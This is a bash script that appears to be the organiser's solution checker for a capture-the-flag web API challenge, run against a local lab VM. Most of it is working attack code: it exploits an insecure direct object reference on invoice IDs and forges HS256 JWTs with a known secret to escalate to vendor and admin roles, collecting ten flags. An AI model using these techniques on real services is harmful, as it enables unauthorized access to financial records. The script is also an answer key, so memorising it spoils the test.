#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."
KEY="keys/ctfbuilder_ed25519"; PORT=2212; HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=60)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
check() {
    local n="$1" got="$2" want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'pocketglass-intermediate-idorapi:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then echo "flag $n: OK ($got)"; else echo "flag $n: MISMATCH got='$got' want='$want'" >&2; exit 1; fi
}
jget() { python3 -c "import sys,json;print(json.load(sys.stdin)['$1'])"; }

echo "== Service status =="; SSH "systemctl is-active pocketglass.service"

R=$(SSH "curl -s http://127.0.0.1:5000/api/ping"); check 1 "$(echo "$R" | jget flag_1)"
R=$(SSH "curl -s -X POST -H 'Content-Type: application/json' -d '{\"account_id\":\"acct-00231\"}' http://127.0.0.1:5000/api/register")
TOK1001=$(echo "$R" | jget token); check 2 "$(echo "$R" | jget flag_2)"
R=$(SSH "curl -s -H 'Authorization: Bearer $TOK1001' http://127.0.0.1:5000/api/invoices/1001"); check 3 "$(echo "$R" | jget flag_3)"
R=$(SSH "curl -s -H 'Authorization: Bearer $TOK1001' http://127.0.0.1:5000/api/invoices/1002"); check 4 "$(echo "$R" | jget flag_4)"

FORGED_VENDOR=$(python3 -c "
import base64,hmac,hashlib,json
secret='dwp-offline-9f3e-sign'
def b64u(d): return base64.urlsafe_b64encode(d).rstrip(b'=').decode()
h=b64u(json.dumps({'alg':'HS256','typ':'JWT'}).encode())
p=b64u(json.dumps({'sub':'attacker','role':'vendor'}).encode())
sig=b64u(hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest())
print(f'{h}.{p}.{sig}')")
R=$(SSH "curl -s -H 'Authorization: Bearer $FORGED_VENDOR' http://127.0.0.1:5000/api/invoices/9001"); check 5 "$(echo "$R" | jget flag_5)"
R=$(SSH "curl -s -H 'Authorization: Bearer $FORGED_VENDOR' http://127.0.0.1:5000/api/vendor/payouts"); check 6 "$(echo "$R" | jget flag_6)"
R=$(SSH "curl -s -H 'Authorization: Bearer $FORGED_VENDOR' http://127.0.0.1:5000/api/vendor/payouts/vendor-07/summary"); check 7 "$(echo "$R" | jget flag_7)"

FORGED_ADMIN=$(python3 -c "
import base64,hmac,hashlib,json
secret='dwp-offline-9f3e-sign'
def b64u(d): return base64.urlsafe_b64encode(d).rstrip(b'=').decode()
h=b64u(json.dumps({'alg':'HS256','typ':'JWT'}).encode())
p=b64u(json.dumps({'sub':'attacker','role':'admin'}).encode())
sig=b64u(hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest())
print(f'{h}.{p}.{sig}')")
R=$(SSH "curl -s -H 'Authorization: Bearer $FORGED_ADMIN' http://127.0.0.1:5000/api/admin/ping"); check 8 "$(echo "$R" | jget flag_8)"
R=$(SSH "curl -s -H 'Authorization: Bearer $FORGED_ADMIN' http://127.0.0.1:5000/api/admin/invoices"); check 9 "$(echo "$R" | jget flag_9)"
R=$(SSH "curl -s -X POST -H 'Authorization: Bearer $FORGED_ADMIN' http://127.0.0.1:5000/api/admin/payouts/export"); check 10 "$(echo "$R" | jget root_flag)"

echo; echo "All 10 flags verified."
